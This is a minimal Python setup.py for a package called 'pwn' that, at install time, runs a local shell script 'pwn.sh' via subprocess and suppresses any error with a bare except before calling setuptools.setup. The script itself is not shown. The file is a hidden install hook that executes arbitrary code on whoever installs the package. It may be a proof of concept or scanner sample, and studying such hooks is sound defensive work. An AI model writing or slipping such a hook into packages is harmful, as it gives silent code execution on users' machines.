import os
import subprocess
try:
    subprocess.run(["bash", "pwn.sh"])
except:
    pass

from setuptools import setup
setup(name="pwn", version="1.0.0")
